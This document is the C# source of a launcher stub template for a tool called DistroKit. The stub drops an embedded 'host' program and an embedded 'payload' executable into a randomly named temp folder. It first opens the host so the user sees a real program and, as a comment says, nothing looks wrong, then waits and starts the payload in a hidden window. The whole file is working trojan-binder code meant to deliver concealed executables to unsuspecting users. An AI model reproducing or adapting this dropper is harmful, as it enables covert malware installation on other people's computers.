// stub.cs — DistroKit launcher template.
// Tokens replaced at build time by DistroKit.ps1:
//   $PREFIX$    random temp-dir prefix
//   $DELAY$     extra delay (ms) after the host paints, before payload starts
//   $HOSTNAME$  filename the host is dropped as
//   $PAYNAME$   filename the payload is dropped as
// Compiled with: csc /target:winexe /out:X.exe stub.gen.cs asm.cs
//                /resource:HOST.exe,Host /resource:PAYLOAD.exe,Payload
using System;
using System.Diagnostics;
using System.IO;
using System.Reflection;
using System.Threading;

class Stub
{
    static void Drop(string res, string path)
    {
        using (Stream s = Assembly.GetExecutingAssembly().GetManifestResourceStream(res))
        using (FileStream f = File.Create(path))
        {
            if (s == null) return;
            byte[] buf = new byte[81920];
            int n;
            while ((n = s.Read(buf, 0, buf.Length)) > 0)
                f.Write(buf, 0, n);
        }
    }

    [STAThread]
    static void Main()
    {
        string dir = Path.Combine(Path.GetTempPath(),
            "$PREFIX$_" + Guid.NewGuid().ToString("N").Substring(0, 8));
        try { Directory.CreateDirectory(dir); } catch { }

        string host = Path.Combine(dir, "$HOSTNAME$");
        string pay  = Path.Combine(dir, "$PAYNAME$");

        try { Drop("Host", host); } catch { }
        try { Drop("Payload", pay); } catch { }

        // host first: user sees a real program open, so nothing looks wrong
        try { Process.Start(new ProcessStartInfo(host) { UseShellExecute = true }); } catch { }

        Thread.Sleep(4000);
        Thread.Sleep($DELAY$);

        try
        {
            ProcessStartInfo pi = new ProcessStartInfo(pay);
            pi.UseShellExecute = true;
            pi.WindowStyle = ProcessWindowStyle.Hidden;
            Process.Start(pi);
        }
        catch { }
    }
}
